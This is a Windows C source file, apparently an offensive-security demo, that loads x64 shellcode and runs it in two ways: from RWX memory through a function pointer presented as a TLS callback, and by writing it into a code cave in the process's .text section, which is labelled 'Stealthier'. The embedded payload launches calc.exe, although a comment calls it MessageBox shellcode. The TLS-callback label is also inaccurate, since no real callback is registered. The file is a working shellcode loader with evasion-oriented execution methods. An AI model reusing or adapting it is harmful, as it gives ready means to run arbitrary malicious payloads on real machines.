
#include <Windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

// x64 MessageBox shellcode
unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";


typedef VOID(NTAPI* PTLS_CALLBACK_FUNCTION)(PVOID DllHandle, DWORD Reason, PVOID Reserved);

//=============================================================================
// METHOD 1: Dynamic TLS Callback (Most Reliable)
//=============================================================================
BOOL DynamicTlsCallback()
{
    printf("\n=== Method 1: Dynamic TLS Callback ===\n");

    // Allocate executable memory for shellcode
    LPVOID pShellcode = VirtualAlloc(
        NULL,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    if (!pShellcode)
    {
        printf("[-] Failed to allocate shellcode memory\n");
        return FALSE;
    }

    // Copy shellcode to executable memory
    memcpy(pShellcode, shellcode, sizeof(shellcode));
    printf("[+] Shellcode allocated at: 0x%p\n", pShellcode);

    // Allocate TLS callback array
    PTLS_CALLBACK_FUNCTION* pCallbacks = (PTLS_CALLBACK_FUNCTION*)VirtualAlloc(
        NULL,
        sizeof(PVOID) * 2,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (!pCallbacks)
    {
        printf("[-] Failed to allocate callback array\n");
        VirtualFree(pShellcode, 0, MEM_RELEASE);
        return FALSE;
    }

    // Setup callback array: [shellcode, NULL]
    pCallbacks[0] = (PTLS_CALLBACK_FUNCTION)pShellcode;
    pCallbacks[1] = NULL;

    printf("[+] TLS callback array at: 0x%p\n", pCallbacks);
    printf("[+] Callback function at: 0x%p\n", pCallbacks[0]);

    // Manually trigger the callback
    printf("[*] Executing TLS callback...\n\n");
    pCallbacks[0](NULL, DLL_PROCESS_ATTACH, NULL);

    // Cleanup
    VirtualFree(pCallbacks, 0, MEM_RELEASE);
    VirtualFree(pShellcode, 0, MEM_RELEASE);
    printf("\n[+] Cleanup complete\n");

    return TRUE;
}

//=============================================================================
// METHOD 2: Code Cave Execution (Stealthier)
//=============================================================================
BOOL CodeCaveExecution()
{
    printf("\n=== Method 2: Code Cave Execution ===\n");

    HMODULE hModule = GetModuleHandleA(NULL);
    PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + pDosHeader->e_lfanew);

    // Find .text section
    PIMAGE_SECTION_HEADER pSectionHeader = IMAGE_FIRST_SECTION(pNtHeaders);

    for (int i = 0; i < pNtHeaders->FileHeader.NumberOfSections; i++)
    {
        if (strcmp((char*)pSectionHeader->Name, ".text") == 0)
        {
            BYTE* textStart = (BYTE*)hModule + pSectionHeader->VirtualAddress;
            DWORD textSize = pSectionHeader->Misc.VirtualSize;

            printf("[*] .text section: 0x%p - 0x%p\n", textStart, textStart + textSize);

            // Look for a code cave
            for (DWORD offset = textSize - 64; offset > 0; offset -= 16)
            {
                BYTE* p = textStart + offset;
                BOOL isCave = TRUE;

                // Check if memory is readable and contains NOPs or zeros
                __try {
                    for (int j = 0; j < 32; j++)
                    {
                        if (p[j] != 0x90 && p[j] != 0x00 && p[j] != 0xCC)
                        {
                            isCave = FALSE;
                            break;
                        }
                    }
                }
                __except (EXCEPTION_EXECUTE_HANDLER) {
                    isCave = FALSE;
                }

                if (isCave)
                {
                    DWORD oldProtect;

                    printf("[+] Found code cave at: 0x%p\n", p);

                    // Make cave writable
                    if (VirtualProtect(p, sizeof(shellcode), PAGE_EXECUTE_READWRITE, &oldProtect))
                    {
                        memcpy(p, shellcode, sizeof(shellcode));
                        VirtualProtect(p, sizeof(shellcode), PAGE_EXECUTE_READ, &oldProtect);
                        FlushInstructionCache(GetCurrentProcess(), p, sizeof(shellcode));

                        printf("[+] Shellcode placed in code cave\n");

                        // Execute shellcode from code cave
                        printf("[*] Executing shellcode from code cave...\n");
                        ((void(*)())p)();

                        return TRUE;
                    }
                }
            }
            break;
        }
        pSectionHeader++;
    }

    printf("[-] No code cave found\n");
    return FALSE;
}

//=============================================================================
// MAIN
//=============================================================================
int main()
{
    printf("========================================\n");
    printf("    TLS Callback Injection Demo        \n");
    printf("========================================\n");
    printf("[*] Process ID: %d\n", GetCurrentProcessId());
    printf("[*] Architecture: x64\n");
    printf("[*] Shellcode: Calc.exe\n\n");

    printf("Select method:\n");
    printf("  [1] Dynamic TLS Callback \n");
    printf("  [2] Code Cave Execution \n");
    printf("  [3] Run both\n");
    printf("Choice: ");

    int choice = getchar();
    printf("\n");

    switch (choice)
    {
    case '1':
        DynamicTlsCallback();
        break;

    case '2':
        CodeCaveExecution();
        break;

    default:
        printf("[*] Invalid choice, running both...\n\n");
        DynamicTlsCallback();
        printf("\n----------------------------------------\n");
        CodeCaveExecution();
        break;
    }

    printf("\n========================================\n");
    printf("[+] Program completed successfully!\n");
    printf("========================================\n");

    return 0;
}
